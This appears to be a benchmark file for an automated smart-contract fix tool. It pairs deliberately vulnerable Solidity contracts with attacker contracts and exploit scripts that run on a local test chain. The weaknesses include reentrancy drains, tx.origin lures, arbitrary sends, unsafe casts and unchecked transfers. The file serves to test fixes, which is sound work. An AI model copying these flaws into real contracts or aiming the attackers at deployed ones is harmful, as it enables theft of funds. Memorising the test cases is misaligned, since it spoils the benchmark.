// Benchmark for Neuro fix: small contracts with a real, exploitable weakness of the kind the audit tools report.
//
// Every case has
//   source   the vulnerable contract (+ helper contracts for the attack); the flagged line ends in `// @bench-finding`
//   finding  the tool/rule the audit would report on that line
//   exploit  runs the attack on a fresh chain; true = the attack (or the bug) worked
//   works    runs normal use on a fresh chain; true = honest users still get what they should
// A fix counts as correct only when the patched source compiles, the attack no longer works, and normal use still
// works. The runner is zetaphy-create/scripts/fix-bench.js (it has solc and an EVM).
//
// The contracts are written for this benchmark (no third-party code). `env` gives: deploy(name, args, from, value),
// balance(who), accounts deployer/alice/mallory, and `ok(promise)` = did the transaction go through.

const E = 10n ** 18n;

export const CASES = [
  {
    name: 'reentrancy: withdraw pays before it zeroes the balance',
    finding: { tool: 'slither', rule: 'reentrancy-eth', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Bank {
    mapping(address => uint256) public balances;
    function deposit() external payable { balances[msg.sender] += msg.value; }
    function withdraw() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "nothing to withdraw");
        (bool ok, ) = msg.sender.call{value: amount}(""); // @bench-finding
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}
contract Attacker {
    Bank public bank;
    uint256 public hits;
    constructor(Bank b) { bank = b; }
    function attack() external payable { bank.deposit{value: msg.value}(); bank.withdraw(); }
    receive() external payable { if (hits < 5 && address(bank).balance >= msg.value) { hits++; bank.withdraw(); } }
}
contract Saver {
    Bank public bank;
    constructor(Bank b) { bank = b; }
    function save() external payable { bank.deposit{value: msg.value}(); }
    function take() external { bank.withdraw(); }
    receive() external payable {}
}`,
    async exploit(env) {
      const bank = await env.deploy('Bank');
      await bank.send('alice', 'deposit', [], 10n * E);
      const a = await env.deploy('Attacker', [bank.address], 'mallory');
      await env.ok(a.send('mallory', 'attack', [], E));
      return (await env.balance(a.address)) > E;
    },
    async works(env) {
      const bank = await env.deploy('Bank');
      const s = await env.deploy('Saver', [bank.address]);
      if (!(await env.ok(s.send('alice', 'save', [], 2n * E)))) return false;
      if (!(await env.ok(s.send('alice', 'take')))) return false;
      return (await env.balance(s.address)) === 2n * E && (await env.balance(bank.address)) === 0n;
    },
  },
  {
    name: 'cross-function reentrancy: transfer() entered during withdraw()',
    finding: { tool: 'slither', rule: 'reentrancy-eth', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Bank2 {
    mapping(address => uint256) public balances;
    function deposit() external payable { balances[msg.sender] += msg.value; }
    function transfer(address to, uint256 amount) external {
        require(balances[msg.sender] >= amount, "balance");
        balances[msg.sender] -= amount;
        balances[to] += amount;
    }
    function withdraw() external {
        uint256 amount = balances[msg.sender];
        (bool ok, ) = msg.sender.call{value: amount}(""); // @bench-finding
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}
contract Attacker2 {
    Bank2 public bank;
    address public friend;
    constructor(Bank2 b, address f) { bank = b; friend = f; }
    function attack() external payable { bank.deposit{value: msg.value}(); bank.withdraw(); }
    receive() external payable {
        uint256 b = bank.balances(address(this));
        if (msg.sender == address(bank) && b > 0) bank.transfer(friend, b);
    }
}`,
    async exploit(env) {
      const bank = await env.deploy('Bank2');
      await bank.send('alice', 'deposit', [], 10n * E);
      const a = await env.deploy('Attacker2', [bank.address, env.addr('mallory')], 'mallory');
      await env.ok(a.send('mallory', 'attack', [], E));
      return (await bank.call('balances', [env.addr('mallory')])) > 0n && (await env.balance(a.address)) === E;
    },
    async works(env) {
      const bank = await env.deploy('Bank2');
      await bank.send('alice', 'deposit', [], 3n * E);
      if (!(await env.ok(bank.send('alice', 'transfer', [env.addr('mallory'), E])))) return false;
      if (!(await env.ok(bank.send('mallory', 'withdraw')))) return false;
      return (await bank.call('balances', [env.addr('alice')])) === 2n * E && (await bank.call('balances', [env.addr('mallory')])) === 0n;
    },
  },
  {
    name: 'reentrancy flagged on code that is already safe: the fix must not break it',
    finding: { tool: 'aderyn', rule: 'reentrancy-state-change', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Payout {
    mapping(address => uint256) public owed;
    uint256 public paidCount;
    function credit(address who) external payable { owed[who] += msg.value; }
    function pay() external {
        uint256 amount = owed[msg.sender];
        owed[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "send failed");
        paidCount += 1; // @bench-finding
    }
}`,
    async exploit() { return false; }, // nothing to exploit: only "works" counts
    async works(env) {
      const p = await env.deploy('Payout');
      await p.send('alice', 'credit', [env.addr('mallory')], E);
      const before = await env.balance('mallory');
      if (!(await env.ok(p.send('mallory', 'pay')))) return false;
      return (await env.balance('mallory')) - before === E && (await p.call('paidCount')) === 1n;
    },
  },
  {
    name: 'unchecked transfer: deposit credits a transferFrom that returned false',
    finding: { tool: 'slither', rule: 'unchecked-transfer', severity: 'high' },
    source: `pragma solidity ^0.8.20;
interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}
contract FalseToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function transfer(address to, uint256 a) external returns (bool) {
        if (balanceOf[msg.sender] < a) return false;
        balanceOf[msg.sender] -= a; balanceOf[to] += a; return true;
    }
    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        if (balanceOf[f] < a || allowance[f][msg.sender] < a) return false;
        allowance[f][msg.sender] -= a; balanceOf[f] -= a; balanceOf[to] += a; return true;
    }
}
contract Vault {
    IERC20 public token;
    mapping(address => uint256) public credit;
    constructor(IERC20 t) { token = t; }
    function deposit(uint256 a) external {
        token.transferFrom(msg.sender, address(this), a); // @bench-finding
        credit[msg.sender] += a;
    }
    function withdraw(uint256 a) external {
        require(credit[msg.sender] >= a, "credit");
        credit[msg.sender] -= a;
        require(token.transfer(msg.sender, a), "transfer");
    }
}`,
    async exploit(env) {
      const t = await env.deploy('FalseToken');
      const v = await env.deploy('Vault', [t.address]);
      await env.ok(v.send('mallory', 'deposit', [100n * E]));
      return (await v.call('credit', [env.addr('mallory')])) > 0n;
    },
    async works(env) {
      const t = await env.deploy('FalseToken');
      const v = await env.deploy('Vault', [t.address]);
      await t.send('alice', 'mint', [env.addr('alice'), 50n * E]);
      await t.send('alice', 'approve', [v.address, 50n * E]);
      if (!(await env.ok(v.send('alice', 'deposit', [50n * E])))) return false;
      if (!(await env.ok(v.send('alice', 'withdraw', [50n * E])))) return false;
      return (await t.call('balanceOf', [env.addr('alice')])) === 50n * E;
    },
  },
  {
    name: 'unchecked transfer to a token that returns nothing (USDT-style) must still work after the fix',
    finding: { tool: 'slither', rule: 'unchecked-transfer', severity: 'high' },
    source: `pragma solidity ^0.8.20;
interface IERC20 { function transfer(address to, uint256 amount) external returns (bool); }
contract NoReturnToken {
    mapping(address => uint256) public balanceOf;
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function transfer(address to, uint256 a) external { require(balanceOf[msg.sender] >= a, "balance"); balanceOf[msg.sender] -= a; balanceOf[to] += a; }
}
contract Payer {
    IERC20 public token;
    constructor(IERC20 t) { token = t; }
    function payOut(address to, uint256 a) external {
        token.transfer(to, a); // @bench-finding
    }
}`,
    async exploit() { return false; },
    async works(env) {
      const t = await env.deploy('NoReturnToken');
      const p = await env.deploy('Payer', [t.address]);
      await t.send('alice', 'mint', [p.address, 10n * E]);
      if (!(await env.ok(p.send('alice', 'payOut', [env.addr('mallory'), 4n * E])))) return false;
      return (await t.call('balanceOf', [env.addr('mallory')])) === 4n * E;
    },
    // The original cannot pay out at all (decoding the missing bool reverts): only the fixed code is held to "works".
    originalWorks: false,
  },
  {
    name: 'unsafe cast: a uint64 copy of the amount passes the limit check',
    finding: { tool: 'aderyn', rule: 'unsafe-casting', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Faucet {
    mapping(address => uint256) public used;
    uint256 public constant LIMIT = 1 ether;
    receive() external payable {}
    function claim(uint256 amount) external {
        uint64 asked = uint64(amount); // @bench-finding
        require(used[msg.sender] + asked <= LIMIT, "over limit");
        used[msg.sender] += asked;
        payable(msg.sender).transfer(amount);
    }
}`,
    async exploit(env) {
      const f = await env.deploy('Faucet');
      await f.sendValue('alice', 100n * E);
      const before = await env.balance('mallory');
      await env.ok(f.send('mallory', 'claim', [(1n << 64n) + E / 10n]));
      return (await env.balance('mallory')) - before > E;
    },
    async works(env) {
      const f = await env.deploy('Faucet');
      await f.sendValue('alice', 100n * E);
      const before = await env.balance('mallory');
      if (!(await env.ok(f.send('mallory', 'claim', [E / 2n])))) return false;
      return (await env.balance('mallory')) - before === E / 2n;
    },
  },
  {
    name: 'tx.origin: a contract the owner calls can empty the wallet',
    finding: { tool: 'slither', rule: 'tx-origin', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract OwnerWallet {
    address public owner;
    constructor() payable { owner = msg.sender; }
    receive() external payable {}
    function withdrawAll(address payable to) external {
        require(tx.origin == owner, "not owner"); // @bench-finding
        to.transfer(address(this).balance);
    }
}
contract Prize {
    OwnerWallet public w;
    address payable public thief;
    constructor(OwnerWallet x, address payable t) { w = x; thief = t; }
    function claimPrize() external { w.withdrawAll(thief); }
}`,
    async exploit(env) {
      const w = await env.deploy('OwnerWallet', [], 'alice', 5n * E);
      const p = await env.deploy('Prize', [w.address, env.addr('mallory')], 'mallory');
      const before = await env.balance('mallory');
      await env.ok(p.send('alice', 'claimPrize'));
      return (await env.balance('mallory')) > before;
    },
    async works(env) {
      const w = await env.deploy('OwnerWallet', [], 'alice', 5n * E);
      const to = '0x000000000000000000000000000000000000bEEF';
      if (!(await env.ok(w.send('alice', 'withdrawAll', [to])))) return false;
      return (await env.balance(to)) === 5n * E;
    },
  },
  {
    name: '^ used as a power: the price is 5 * 24 instead of 5 * 10**18',
    finding: { tool: 'slither', rule: 'incorrect-exp', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Pricing {
    uint256 public constant UNIT = 10 ^ 18; // @bench-finding
    function price() external pure returns (uint256) { return 5 * UNIT; }
}`,
    async exploit(env) { return (await (await env.deploy('Pricing')).call('price')) !== 5n * E; },
    async works(env) { return (await (await env.deploy('Pricing')).call('price')) === 5n * E; },
    originalWorks: false,
  },
  {
    name: 'abi.encodePacked collision: ("ab","c") claims what was allowed for ("a","bc")',
    finding: { tool: 'slither', rule: 'encode-packed-collision', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Claims {
    address public admin;
    mapping(bytes32 => bool) public allowed;
    mapping(bytes32 => bool) public done;
    constructor() { admin = msg.sender; }
    function key(string memory a, string memory b) public pure returns (bytes32) {
        return keccak256(abi.encodePacked(a, b)); // @bench-finding
    }
    function allow(string memory a, string memory b) external { require(msg.sender == admin, "admin"); allowed[key(a, b)] = true; }
    function claim(string memory a, string memory b) external {
        bytes32 k = key(a, b);
        require(allowed[k] && !done[k], "not allowed");
        done[k] = true;
    }
}`,
    async exploit(env) {
      const c = await env.deploy('Claims', [], 'alice');
      await c.send('alice', 'allow', ['a', 'bc']);
      return env.ok(c.send('mallory', 'claim', ['ab', 'c']));
    },
    async works(env) {
      const c = await env.deploy('Claims', [], 'alice');
      await c.send('alice', 'allow', ['a', 'bc']);
      return env.ok(c.send('mallory', 'claim', ['a', 'bc']));
    },
  },
  {
    name: 'divide before multiply: small payments pay no fee',
    finding: { tool: 'slither', rule: 'divide-before-multiply', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Fees {
    uint256 public constant RATE = 30;
    function fee(uint256 amount) external pure returns (uint256) {
        return amount / 1000 * RATE; // @bench-finding
    }
}`,
    async exploit(env) { return (await (await env.deploy('Fees')).call('fee', [999n])) === 0n; },
    async works(env) {
      const f = await env.deploy('Fees');
      return (await f.call('fee', [1_000_000n])) === 30_000n && (await f.call('fee', [999n])) === 29n;
    },
    originalWorks: false,
  },
  {
    name: 'arbitrary send: anyone can send the contract balance anywhere (needs a decision, not a mechanical rewrite)',
    finding: { tool: 'slither', rule: 'arbitrary-send-eth', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Treasury {
    address public owner;
    constructor() payable { owner = msg.sender; }
    function payOut(address payable to, uint256 amount) external {
        to.transfer(amount); // @bench-finding
    }
}`,
    async exploit(env) {
      const t = await env.deploy('Treasury', [], 'alice', 5n * E);
      const before = await env.balance('mallory');
      await env.ok(t.send('mallory', 'payOut', [env.addr('mallory'), 5n * E]));
      return (await env.balance('mallory')) > before;
    },
    async works(env) {
      const t = await env.deploy('Treasury', [], 'alice', 5n * E);
      const to = '0x000000000000000000000000000000000000bEEF';
      if (!(await env.ok(t.send('alice', 'payOut', [to, 2n * E])))) return false;
      return (await env.balance(to)) === 2n * E;
    },
  },
  {
    name: 'arbitrary transferFrom: a caller-chosen "from" drains anyone who approved the contract',
    finding: { tool: 'slither', rule: 'arbitrary-send-erc20', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract SimpleToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        require(balanceOf[f] >= a && allowance[f][msg.sender] >= a, "no");
        allowance[f][msg.sender] -= a; balanceOf[f] -= a; balanceOf[to] += a; return true;
    }
}
contract Router {
    SimpleToken public token;
    mapping(address => uint256) public deposited;
    constructor(SimpleToken t) { token = t; }
    function depositFor(address from, uint256 a) external {
        require(token.transferFrom(from, address(this), a), "transfer"); // @bench-finding
        deposited[msg.sender] += a;
    }
}`,
    async exploit(env) {
      const t = await env.deploy('SimpleToken');
      const r = await env.deploy('Router', [t.address]);
      await t.send('alice', 'mint', [env.addr('alice'), 10n * E]);
      await t.send('alice', 'approve', [r.address, 10n * E]);
      await env.ok(r.send('mallory', 'depositFor', [env.addr('alice'), 10n * E]));
      return (await r.call('deposited', [env.addr('mallory')])) > 0n;
    },
    async works(env) {
      const t = await env.deploy('SimpleToken');
      const r = await env.deploy('Router', [t.address]);
      await t.send('alice', 'mint', [env.addr('alice'), 10n * E]);
      await t.send('alice', 'approve', [r.address, 10n * E]);
      if (!(await env.ok(r.send('alice', 'depositFor', [env.addr('alice'), 4n * E])))) return false;
      return (await r.call('deposited', [env.addr('alice')])) === 4n * E;
    },
  },
];

// Held-out variants: written after the rules, in other shapes (multi-line headers, `returns`, modifiers, custom errors,
// casts on the receiver, Ownable-style owner(), braces inside strings). The rules were not changed to fit them.
export const VARIANTS = [
  {
    name: 'reentrancy, multi-line header with a modifier and returns, a "{" inside a string',
    finding: { tool: 'slither', rule: 'reentrancy-eth', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Pool {
    mapping(address => uint256) public shares;
    bool public open = true;
    modifier whenOpen() { require(open, "closed {for now}"); _; }
    function join() external payable whenOpen { shares[msg.sender] += msg.value; }
    function leave()
        external
        whenOpen
        returns (uint256 paid)
    {
        paid = shares[msg.sender];
        (bool ok, ) = payable(msg.sender).call{value: paid}(""); // @bench-finding
        require(ok, "pay {failed}");
        shares[msg.sender] = 0;
    }
}
contract PoolAttacker {
    Pool public pool;
    uint256 public n;
    constructor(Pool p) { pool = p; }
    function go() external payable { pool.join{value: msg.value}(); pool.leave(); }
    receive() external payable { if (n < 4 && address(pool).balance >= msg.value) { n++; pool.leave(); } }
}
contract PoolUser {
    Pool public pool;
    constructor(Pool p) { pool = p; }
    function go() external payable { pool.join{value: msg.value}(); pool.leave(); }
    receive() external payable {}
}`,
    async exploit(env) {
      const p = await env.deploy('Pool');
      await p.send('alice', 'join', [], 10n * E);
      const a = await env.deploy('PoolAttacker', [p.address]);
      await env.ok(a.send('mallory', 'go', [], E));
      return (await env.balance(a.address)) > E;
    },
    async works(env) {
      const p = await env.deploy('Pool');
      const u = await env.deploy('PoolUser', [p.address]);
      if (!(await env.ok(u.send('alice', 'go', [], 2n * E)))) return false;
      return (await env.balance(u.address)) === 2n * E;
    },
  },
  {
    name: 'unchecked transfer through a cast receiver: IERC20(token).transfer(...)',
    finding: { tool: 'slither', rule: 'unchecked-transfer', severity: 'high' },
    source: `pragma solidity ^0.8.20;
interface IERC20 { function transfer(address to, uint256 amount) external returns (bool); }
contract FalseToken2 {
    mapping(address => uint256) public balanceOf;
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function transfer(address to, uint256 a) external returns (bool) {
        if (balanceOf[msg.sender] < a) return false;
        balanceOf[msg.sender] -= a; balanceOf[to] += a; return true;
    }
}
contract Rewards {
    address public token;
    mapping(address => bool) public claimed;
    constructor(address t) { token = t; }
    function claim() external {
        require(!claimed[msg.sender], "claimed");
        claimed[msg.sender] = true;
        IERC20(token).transfer(msg.sender, 1 ether); // @bench-finding
    }
}`,
    // the bug: an empty reward pool marks the user as paid although nothing was sent
    async exploit(env) {
      const t = await env.deploy('FalseToken2');
      const r = await env.deploy('Rewards', [t.address]);
      await env.ok(r.send('alice', 'claim'));
      return (await r.call('claimed', [env.addr('alice')])) === true && (await t.call('balanceOf', [env.addr('alice')])) === 0n;
    },
    async works(env) {
      const t = await env.deploy('FalseToken2');
      const r = await env.deploy('Rewards', [t.address]);
      await t.send('alice', 'mint', [r.address, 5n * E]);
      if (!(await env.ok(r.send('alice', 'claim')))) return false;
      return (await t.call('balanceOf', [env.addr('alice')])) === E;
    },
  },
  {
    name: 'two unsafe casts on one line (uint128)',
    finding: { tool: 'aderyn', rule: 'unsafe-casting', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Ledger {
    struct Entry { uint128 inAmt; uint128 outAmt; }
    mapping(address => Entry) public entries;
    uint256 public constant CAP = 1000 ether;
    function record(uint256 a, uint256 b) external {
        Entry memory e = Entry(uint128(a), uint128(b)); // @bench-finding
        require(uint256(e.inAmt) + e.outAmt <= CAP, "cap");
        entries[msg.sender] = e;
    }
}`,
    async exploit(env) {
      const l = await env.deploy('Ledger');
      return env.ok(l.send('mallory', 'record', [(1n << 128n) + 1n, 0n]));
    },
    async works(env) {
      const l = await env.deploy('Ledger');
      if (!(await env.ok(l.send('alice', 'record', [3n * E, 2n * E])))) return false;
      const e = await l.call('entries', [env.addr('alice')]);
      return e[0] === 3n * E && e[1] === 2n * E;
    },
  },
  {
    name: 'tx.origin with != and a custom error',
    finding: { tool: 'slither', rule: 'tx-origin', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Vault2 {
    error NotOwner();
    address public owner;
    constructor() payable { owner = msg.sender; }
    function sweep(address payable to) external {
        if (tx.origin != owner) revert NotOwner(); // @bench-finding
        to.transfer(address(this).balance);
    }
}
contract Lure {
    Vault2 public v;
    constructor(Vault2 x) { v = x; }
    function free() external { v.sweep(payable(address(0xBAD))); }
}`,
    async exploit(env) {
      const v = await env.deploy('Vault2', [], 'alice', 3n * E);
      const l = await env.deploy('Lure', [v.address], 'mallory');
      await env.ok(l.send('alice', 'free'));
      return (await env.balance('0x0000000000000000000000000000000000000BAD')) > 0n;
    },
    async works(env) {
      const v = await env.deploy('Vault2', [], 'alice', 3n * E);
      const to = '0x000000000000000000000000000000000000bEEF';
      if (!(await env.ok(v.send('alice', 'sweep', [to])))) return false;
      return (await env.balance(to)) === 3n * E;
    },
  },
  {
    name: 'arbitrary send in an Ownable-style contract (owner() getter, multi-line header)',
    finding: { tool: 'slither', rule: 'arbitrary-send-eth', severity: 'high' },
    source: `pragma solidity ^0.8.20;
abstract contract Owned {
    address private _owner;
    constructor() { _owner = msg.sender; }
    function owner() public view returns (address) { return _owner; }
}
contract Fund is Owned {
    receive() external payable {}
    function release(
        address payable to,
        uint256 amount
    ) external {
        to.transfer(amount); // @bench-finding
    }
}`,
    async exploit(env) {
      const f = await env.deploy('Fund', [], 'alice');
      await f.sendValue('alice', 4n * E);
      const before = await env.balance('mallory');
      await env.ok(f.send('mallory', 'release', [env.addr('mallory'), 4n * E]));
      return (await env.balance('mallory')) > before;
    },
    async works(env) {
      const f = await env.deploy('Fund', [], 'alice');
      await f.sendValue('alice', 4n * E);
      const to = '0x000000000000000000000000000000000000bEEF';
      if (!(await env.ok(f.send('alice', 'release', [to, E])))) return false;
      return (await env.balance(to)) === E;
    },
  },
  {
    name: 'arbitrary send in a contract with no owner at all (no safe mechanical fix exists)',
    finding: { tool: 'slither', rule: 'arbitrary-send-eth', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Jar {
    receive() external payable {}
    function take(address payable to) external {
        to.transfer(address(this).balance); // @bench-finding
    }
}`,
    async exploit(env) {
      const j = await env.deploy('Jar');
      await j.sendValue('alice', 2n * E);
      const before = await env.balance('mallory');
      await env.ok(j.send('mallory', 'take', [env.addr('mallory')]));
      return (await env.balance('mallory')) > before;
    },
    async works() { return true; },
  },
  {
    name: 'divide before multiply on a struct field',
    finding: { tool: 'slither', rule: 'divide-before-multiply', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Interest {
    struct Plan { uint256 rate; }
    Plan public plan = Plan(7);
    uint256 public constant DENOM = 100;
    function due(uint256 amount) external view returns (uint256) {
        Plan memory s = plan;
        return amount / DENOM * s.rate; // @bench-finding
    }
}`,
    async exploit(env) { return (await (await env.deploy('Interest')).call('due', [99n])) === 0n; },
    async works(env) {
      const i = await env.deploy('Interest');
      return (await i.call('due', [10_000n])) === 700n && (await i.call('due', [99n])) === 6n;
    },
    originalWorks: false,
  },
];
